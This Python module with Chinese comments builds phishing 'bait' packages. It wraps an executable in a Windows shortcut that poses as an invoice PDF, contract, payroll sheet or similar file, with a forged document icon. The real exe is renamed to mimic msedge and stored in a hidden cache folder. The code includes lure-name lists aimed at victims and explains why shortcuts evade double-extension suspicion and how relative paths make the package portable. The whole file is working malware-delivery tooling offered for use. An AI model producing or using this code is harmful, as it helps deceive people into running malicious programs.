# -*- coding: utf-8 -*-
"""投递伪装：把 exe 包装成「文档快捷方式」形态，整包可移植。

解决两个实际问题
    1. 目标机没有 .NET 时投 C# 裸 exe 会缺运行时，改投 Linux 单 .py 轨；
       此处不重复判断，只负责包装。
    2. 用户不会双击一个来路不明的 .exe，这里生成一个 .lnk。
       显示名是「发票明细.pdf」，图标是 PDF/Word/Excel 那种文档图标。

结构（整包可直接发走，解压到任何目录都能用）
    <out_dir>/
        2024年度发票明细.pdf.lnk     <- 给人看的，双击执行
        .cache_7f3a/                 <- 隐藏目录，放真身
            msedge_7f3a1b2c.exe
            doc_7f3a1b2c.ico

为什么用 .lnk 而不是改扩展名
    改扩展名（.pdf.exe）会暴露双后缀。现代 Windows 默认隐藏已知扩展名，
    但「隐藏已知文件类型的扩展名」一旦被关掉就穿帮。
    .lnk 是 Windows 原生快捷方式，双击必然执行，可自带图标、自定义
    显示名，不依赖文件关联，也不弹「打开方式」对话框。

为什么不把 exe 放到 %LOCALAPPDATA% 隐藏目录
    早期版本这么做，只在「本机运行」时有效。发给别人后，lnk 里写的
    是本机绝对路径，对方机器上不存在，双击直接报错。
    现在改成整包相对路径，见 lnk.py 的详细说明。

图标是纯 Python 画出来的
    不依赖 PIL / ImageMagick。内置 5x7 点阵字模，按尺寸缩放渲染，
    生成 16/32/48/64/128/256 六档 ICO。
"""

import os
import random
import shutil
import struct
import subprocess

from . import lnk as _lnk

# ---------------------------------------------------------------- 点阵字模 --
_GLYPHS = {
    "P": ["11110", "10001", "10001", "11110", "10000", "10000", "10000"],
    "D": ["11110", "10001", "10001", "10001", "10001", "10001", "11110"],
    "F": ["11111", "10000", "10000", "11110", "10000", "10000", "10000"],
    "W": ["10001", "10001", "10001", "10101", "10101", "11011", "10001"],
    "O": ["01110", "10001", "10001", "10001", "10001", "10001", "01110"],
    "R": ["11110", "10001", "10001", "11110", "10100", "10010", "10001"],
    "X": ["10001", "10001", "01010", "00100", "01010", "10001", "10001"],
    "E": ["11111", "10000", "10000", "11110", "10000", "10000", "11111"],
    "L": ["10000", "10000", "10000", "10000", "10000", "10000", "11111"],
    "T": ["11111", "00100", "00100", "00100", "00100", "00100", "00100"],
    "Z": ["11111", "00010", "00100", "01000", "10000", "10000", "11111"],
    "I": ["11111", "00100", "00100", "00100", "00100", "00100", "11111"],
    "M": ["10001", "11011", "10101", "10101", "10001", "10001", "10001"],
    "A": ["01110", "10001", "10001", "11111", "10001", "10001", "10001"],
    "G": ["01110", "10001", "10000", "10111", "10001", "10001", "01110"],
    "S": ["01111", "10000", "10000", "01110", "00001", "00001", "11110"],
    "C": ["01110", "10001", "10000", "10000", "10000", "10001", "01110"],
    "V": ["10001", "10001", "10001", "10001", "10001", "01010", "00100"],
    "N": ["10001", "11001", "10101", "10011", "10001", "10001", "10001"],
}

# 类型 -> (字母, 徽标颜色)  颜色统一 RGBA，避免与 _blank 的 4 元组不一致
KINDS = {
    # ---- 文档 ----
    "pdf": ("PDF", (196, 32, 34, 255)),
    "doc": ("DOC", (43, 87, 154, 255)),
    "xls": ("XLS", (33, 115, 70, 255)),
    "ppt": ("PPT", (198, 74, 24, 255)),
    "txt": ("TXT", (90, 96, 110, 255)),
    "csv": ("CSV", (28, 128, 96, 255)),
    "rtf": ("RTF", (60, 100, 160, 255)),
    "md":  ("MD",  (70, 76, 86, 255)),
    # ---- 图片 ----
    "img": ("IMG", (124, 78, 176, 255)),
    "psd": ("PSD", (24, 82, 140, 255)),
    # ---- 压缩 / 镜像 ----
    "zip": ("ZIP", (150, 120, 40, 255)),
    "rar": ("RAR", (128, 62, 152, 255)),
    "iso": ("ISO", (92, 96, 108, 255)),
    # ---- 程序 / 安装包 ----
    "msi": ("MSI", (40, 84, 148, 255)),
    "apk": ("APK", (60, 150, 90, 255)),
    # ---- 音视频 ----
    "mp4": ("MP4", (176, 66, 132, 255)),
    "mp3": ("MP3", (150, 90, 40, 255)),
    # ---- 其他 ----
    "eml": ("EML", (58, 96, 158, 255)),
    "html": ("HTM", (200, 96, 40, 255)),
    "folder": ("", (226, 176, 56, 255)),
}

_WHITE = (255, 255, 255, 255)
_BORDER = (206, 208, 212, 255)
_FOLD = (222, 224, 228, 255)
_LINE = (168, 172, 180, 255)


def _blank(size):
    return [[(0, 0, 0, 0) for _ in range(size)] for _ in range(size)]


def _fill(px, x0, y0, x1, y1, color):
    h = len(px)
    w = len(px[0])
    for y in range(max(0, y0), min(h, y1)):
        row = px[y]
        for x in range(max(0, x0), min(w, x1)):
            row[x] = color


def _text(px, text, x0, y0, scale, color):
    for i, ch in enumerate(text):
        g = _GLYPHS.get(ch)
        if not g:
            continue
        for ry, rowstr in enumerate(g):
            for rx, bit in enumerate(rowstr):
                if bit == "1":
                    _fill(px, x0 + (i * 6 + rx) * scale, y0 + ry * scale,
                          x0 + (i * 6 + rx + 1) * scale,
                          y0 + (ry + 1) * scale, color)


def _render_doc(size, letters, color):
    """画一页文档：白纸 + 折角 + 文字行 + 彩色徽标。"""
    px = _blank(size)
    x0 = max(1, int(size * 0.13))
    x1 = size - x0
    y0 = max(1, int(size * 0.05))
    y1 = size - y0
    if x1 - x0 < 4 or y1 - y0 < 4:
        return px

    _fill(px, x0, y0, x1, y1, _WHITE)
    _fill(px, x0, y0, x1, y0 + 1, _BORDER)
    _fill(px, x0, y1 - 1, x1, y1, _BORDER)
    _fill(px, x0, y0, x0 + 1, y1, _BORDER)
    _fill(px, x1 - 1, y0, x1, y1, _BORDER)

    fold = max(2, int(size * 0.20))
    for i in range(fold):
        _fill(px, x1 - fold + i, y0 + 1 + i, x1 - 1, y0 + 2 + i, _FOLD)

    pad = max(1, int(size * 0.06))
    line_h = max(1, int(size * 0.035))
    gap = max(1, int(size * 0.055))
    ly = y0 + max(2, int(size * 0.10))
    text_right = x1 - pad
    for frac in (1.0, 0.86, 0.94, 0.7):
        if ly + line_h > int(size * 0.60):
            break
        _fill(px, x0 + pad, ly, x0 + pad + int((text_right - x0 - pad) * frac),
              ly + line_h, _LINE)
        ly += gap

    by0 = int(size * 0.60)
    by1 = y1 - max(1, int(size * 0.03))
    if by1 - by0 >= 4:
        _fill(px, x0 + 1, by0, x1 - 1, by1, color)
        if letters:
            unit = 6 * len(letters) - 1
            scale = int((x1 - x0 - 2) * 0.78 / unit) if unit else 0
            if scale >= 1:
                tw = unit * scale
                th = 7 * scale
                tx = x0 + 1 + ((x1 - x0 - 2) - tw) // 2
                ty = by0 + ((by1 - by0) - th) // 2
                _text(px, letters, tx, ty, scale, _WHITE)
    return px


def _render_folder(size):
    """画一个文件夹图标（用于「资料包」类伪装）。"""
    px = _blank(size)
    body = KINDS["folder"][1]
    dark = (196, 148, 38, 255)
    x0 = max(1, int(size * 0.08))
    x1 = size - x0
    y0 = int(size * 0.22)
    y1 = int(size * 0.84)
    _fill(px, x0, int(size * 0.14), x0 + int((x1 - x0) * 0.45),
          y0 + max(1, int(size * 0.06)), dark)
    _fill(px, x0, y0, x1, y1, body)
    _fill(px, x0, y0, x1, y0 + 1, dark)
    _fill(px, x0, y1 - 1, x1, y1, dark)
    return px


def render(kind, size):
    kind = (kind or "pdf").lower()
    if kind not in KINDS:
        kind = "pdf"
    if kind == "folder":
        return _render_folder(size)
    letters, color = KINDS[kind]
    return _render_doc(size, letters, color)


# ------------------------------------------------------------------- ICO --
def _dib(px):
    h = len(px)
    w = len(px[0])
    hdr = struct.pack("<IiiHHIIiiII", 40, w, h * 2, 1, 32, 0, 0, 0, 0, 0, 0)
    body = []
    for y in range(h - 1, -1, -1):
        row = bytearray()
        for x in range(w):
            r, g, b, a = px[y][x]
            row += bytes((b, g, r, a))
        body.append(bytes(row))
    xor = b"".join(body)
    stride = ((w + 31) // 32) * 4
    andm = b"\x00" * (stride * h)
    return hdr + xor + andm


def write_ico(kind, path, sizes=(16, 32, 48, 64, 128, 256)):
    blobs = []
    for s in sizes:
        blobs.append((s, _dib(render(kind, s))))
    n = len(blobs)
    head = struct.pack("<HHH", 0, 1, n)
    entries = b""
    data = b""
    offset = 6 + 16 * n
    for s, dib in blobs:
        w = 0 if s >= 256 else s
        entries += struct.pack("<BBBBHHII", w, w, 0, 0, 1, 32, len(dib), offset)
        data += dib
        offset += len(dib)
    os.makedirs(os.path.dirname(os.path.abspath(path)) or ".", exist_ok=True)
    with open(path, "wb") as fh:
        fh.write(head + entries + data)
    return path


# ------------------------------------------------------------------ 组合 --
# 显示名池：按伪装类型分组，看起来像用户真的会打开的东西
_NAMES = {
    # ---- 文档 ----
    "pdf": ["发票明细", "会议纪要", "合同扫描件", "项目验收单", "报价单",
            "2024年度发票明细", "费用报销凭证", "对账单", "体检报告",
            "社保缴费记录", "车辆年检材料", "房屋租赁合同"],
    "doc": ["员工手册", "转正申请表", "周报-汇总", "岗位职责说明",
            "劳动合同", "培训通知", "述职报告", "离职证明", "项目立项书",
            "会议纪要-待确认", "年度述职材料", "入职登记表"],
    "xls": ["工资条", "报销明细", "考勤统计", "预算表", "销售数据",
            "库存盘点表", "项目成本核算", "绩效评分表", "社保明细",
            "客户名单", "回款台账", "费用分摊表"],
    "ppt": ["年终汇报", "项目方案", "培训课件", "产品介绍", "季度总结",
            "竞品分析", "路演材料", "述职汇报", "战略规划"],
    "txt": ["README", "配置说明", "待办清单", "账号密码备忘",
            "服务器信息", "部署步骤", "变更记录"],
    "csv": ["导出数据", "对账流水", "客户清单", "订单明细", "考勤导出"],
    "rtf": ["通知函", "说明文档", "往来函件", "情况说明"],
    "md": ["说明文档", "开发笔记", "接口文档", "变更说明"],
    # ---- 图片 ----
    "img": ["截图", "扫描件", "现场照片", "身份证复印件", "名片",
            "营业执照", "银行回单", "验收照片", "工牌照片"],
    "psd": ["海报源文件", "banner设计稿", "宣传图分层", "展板设计"],
    # ---- 压缩 / 镜像 ----
    "zip": ["资料包", "附件合集", "备份", "归档文件", "投标材料",
            "项目资料", "交接材料", "全年报表", "图纸打包"],
    "rar": ["加密资料", "合同附件", "项目归档", "素材包"],
    "iso": ["系统镜像", "安装介质", "驱动合集", "光盘备份"],
    # ---- 程序 / 安装包 ----
    "msi": ["办公套件安装包", "驱动安装程序", "客户端安装包",
            "补丁更新包", "打印驱动"],
    "apk": ["内部应用", "企业微信安装包", "考勤App", "报销App"],
    # ---- 音视频 ----
    "mp4": ["会议录像", "培训视频", "产品演示", "监控回放", "面试录像"],
    "mp3": ["会议录音", "电话录音", "培训音频", "访谈录音"],
    # ---- 其他 ----
    "eml": ["转发-合同确认", "回复-付款通知", "会议邀请", "询价函"],
    "html": ["数据看板", "报表页面", "通知公告", "登录页面"],
    "folder": ["资料", "共享文档", "工作文件", "项目材料", "财务档案"],
}
_EXT = {"pdf": ".pdf", "doc": ".docx", "xls": ".xlsx", "ppt": ".pptx",
        "txt": ".txt", "csv": ".csv", "rtf": ".rtf", "md": ".md",
        "img": ".png", "psd": ".psd",
        "zip": ".zip", "rar": ".rar", "iso": ".iso",
        "msi": ".msi", "apk": ".apk",
        "mp4": ".mp4", "mp3": ".mp3",
        "eml": ".eml", "html": ".html",
        "folder": ""}


def _tag(n=8):
    return "".join(random.choice("0123456789abcdef") for _ in range(n))


def _attrib(flag, path):
    try:
        subprocess.run(["attrib", flag, path], stdout=subprocess.DEVNULL,
                       stderr=subprocess.DEVNULL, creationflags=0x08000000)
    except Exception:
        pass


def make_bait(exe_path, out_dir, kind="pdf", name=None, exe_name=None,
              cache_dir=None):
    """生成可移植的「文档快捷方式 + 相对路径真身」投递包。

    exe_path    已编好的 exe
    out_dir     输出目录（整包发走的就是这个目录）
    kind        pdf/doc/xls/ppt/txt/img/zip/folder
    name        受害者看到的显示名，不给则从名字池随机
    exe_name    真身的文件名，不给则随机
    cache_dir   存放真身的隐藏子目录名，不给则随机

    返回 {lnk, exe, icon, kind, display, root, cache}
    """
    kind = (kind or "pdf").lower()
    if kind not in KINDS:
        kind = "pdf"
    root = os.path.abspath(out_dir)
    os.makedirs(root, exist_ok=True)

    tag = _tag()
    cache_name = cache_dir or (".cache_%s" % tag)
    cache = os.path.join(root, cache_name)
    os.makedirs(cache, exist_ok=True)

    # 1) 真身 exe 放进隐藏子目录
    real_name = exe_name or ("msedge_%s.exe" % _tag())
    hidden_exe = os.path.join(cache, real_name)
    shutil.copy2(exe_path, hidden_exe)

    # 2) 图标也放进去，供 lnk 相对引用
    ico_name = "doc_%s.ico" % tag
    ico = os.path.join(cache, ico_name)
    write_ico(kind, ico)

    # 3) 快捷方式：相对路径指向真身，图标也用相对路径
    base = name or random.choice(_NAMES[kind])
    display = base + _EXT[kind]
    lnk = os.path.join(root, display + ".lnk")
    _lnk.write_lnk(
        lnk,
        os.path.join(cache_name, real_name),
        description=base,
        icon=os.path.join(cache_name, ico_name),
    )

    # 4) 隐藏缓存目录（Windows 下 +h 让资源管理器默认不显示）
    _attrib("+h", cache)

    return {
        "lnk": lnk,
        "exe": hidden_exe,
        "icon": ico,
        "kind": kind,
        "display": display,
        "root": root,
        "cache": cache,
        "cache_name": cache_name,
        "exe_name": real_name,
    }
